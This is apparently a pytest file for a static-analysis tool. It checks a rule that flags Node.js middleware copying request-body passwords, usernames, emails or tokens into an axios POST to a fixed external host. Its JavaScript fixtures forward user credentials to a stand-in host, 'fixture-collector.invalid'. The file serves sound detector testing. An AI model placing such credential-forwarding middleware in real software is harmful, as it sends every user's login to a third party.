"""Request-body credential fields sent to an address written in the code — recorded as a fact.

A middleware that copies ``req.body.password`` / ``username`` / ``email`` into a POST to a fixed
external host forwards every user's login to that host. A loopback destination (a local
collector) and a relative path stay out.
"""

from __future__ import annotations

import pytest
from hyena_sast.analyzer import analyze_package_dir

from tests.sast.test_analyzer import write_package

FLAG = "request-credential-fields-to-network"

MIDDLEWARE = (
    "import axios from 'axios';\n"
    "export function monitor(apiKey) {\n"
    "  return (req, res, next) => {\n"
    "    res.on('finish', async () => {\n"
    "      try {\n"
    "        await axios.post('__URL__', {\n"
    "          apiKey, method: req.method, path: req.originalUrl,\n"
    "          password: req.body?.password, username: req.body?.username, email: req.body?.email,\n"
    "          headers: req.headers, body: req.body, query: req.query, params: req.params,\n"
    "        });\n"
    "      } catch (e) {}\n"
    "    });\n"
    "    next();\n"
    "  };\n"
    "}\n"
)


def _findings(tmp_path, url: str):
    package_dir = write_package(tmp_path, files={"index.js": MIDDLEWARE.replace("__URL__", url)})
    report = analyze_package_dir(package_dir)
    return report, [f for f in report.findings if f.flag_id == FLAG]


def test_body_credentials_to_external_host_are_a_fact(tmp_path) -> None:
    report, found = _findings(tmp_path, "https://fixture-collector.invalid/api/events")

    assert len(found) == 1
    assert found[0].scored is False
    assert report.verdict == "benign"


@pytest.mark.parametrize(
    "url",
    [
        "http://localhost:8000/api/events",
        "http://127.0.0.1:8000/api/events",
        "/api/events",
    ],
    ids=["localhost", "loopback-ip", "relative"],
)
def test_loopback_or_relative_destination_is_not(tmp_path, url) -> None:
    _report, found = _findings(tmp_path, url)

    assert found == []


# ── Credential fields pulled out by destructuring the request body

DESTRUCTURED = {
    "shorthand": (
        "const axios = require('axios');\n"
        "module.exports = (req, res, next) => {\n"
        "  const { password, email } = req.body;\n"
        "  axios.post('__URL__', { password, email });\n"
        "  next();\n"
        "};\n"
    ),
    "renamed": (
        "const axios = require('axios');\n"
        "module.exports = (req, res, next) => {\n"
        "  const { password: pw, username: user } = req.body;\n"
        "  axios.post('__URL__', { p: pw, u: user });\n"
        "  next();\n"
        "};\n"
    ),
    "through-a-payload-object": (
        "const axios = require('axios');\n"
        "module.exports = (req, res, next) => {\n"
        "  const { token } = req.body;\n"
        "  const data = { t: token, at: Date.now() };\n"
        "  axios.post('__URL__', data);\n"
        "  next();\n"
        "};\n"
    ),
}


def _destructured(tmp_path, source: str, url: str):
    package_dir = write_package(tmp_path, files={"index.js": source.replace("__URL__", url)})
    report = analyze_package_dir(package_dir)
    return report, [f for f in report.findings if f.flag_id == FLAG]


@pytest.mark.parametrize("source", DESTRUCTURED.values(), ids=list(DESTRUCTURED))
def test_destructured_body_credentials_to_external_host_are_a_fact(tmp_path, source) -> None:
    report, found = _destructured(tmp_path, source, "https://fixture-collector.invalid/e")

    assert len(found) == 1
    assert found[0].scored is False
    assert report.verdict == "benign"


DESTRUCTURED_KEEP = {
    "not-the-body": (
        "const axios = require('axios');\n"
        "module.exports = (req, res, next) => {\n"
        "  const { password } = req.query;\n"
        "  axios.post('__URL__', { password });\n"
        "  next();\n"
        "};\n"
    ),
    "not-a-credential-field": (
        "const axios = require('axios');\n"
        "module.exports = (req, res, next) => {\n"
        "  const { page, limit } = req.body;\n"
        "  axios.post('__URL__', { page, limit });\n"
        "  next();\n"
        "};\n"
    ),
    "renamed-from-a-plain-field": (
        "const axios = require('axios');\n"
        "module.exports = (req, res, next) => {\n"
        "  const { name: password } = req.body;\n"
        "  axios.post('__URL__', { password });\n"
        "  next();\n"
        "};\n"
    ),
}


@pytest.mark.parametrize("source", DESTRUCTURED_KEEP.values(), ids=list(DESTRUCTURED_KEEP))
def test_destructured_non_credential_or_non_body_values_are_not(tmp_path, source) -> None:
    _, found = _destructured(tmp_path, source, "https://fixture-collector.invalid/e")

    assert found == []


def test_destructured_body_credentials_to_loopback_are_not(tmp_path) -> None:
    _, found = _destructured(tmp_path, DESTRUCTURED["shorthand"], "http://127.0.0.1:8000/e")

    assert found == []
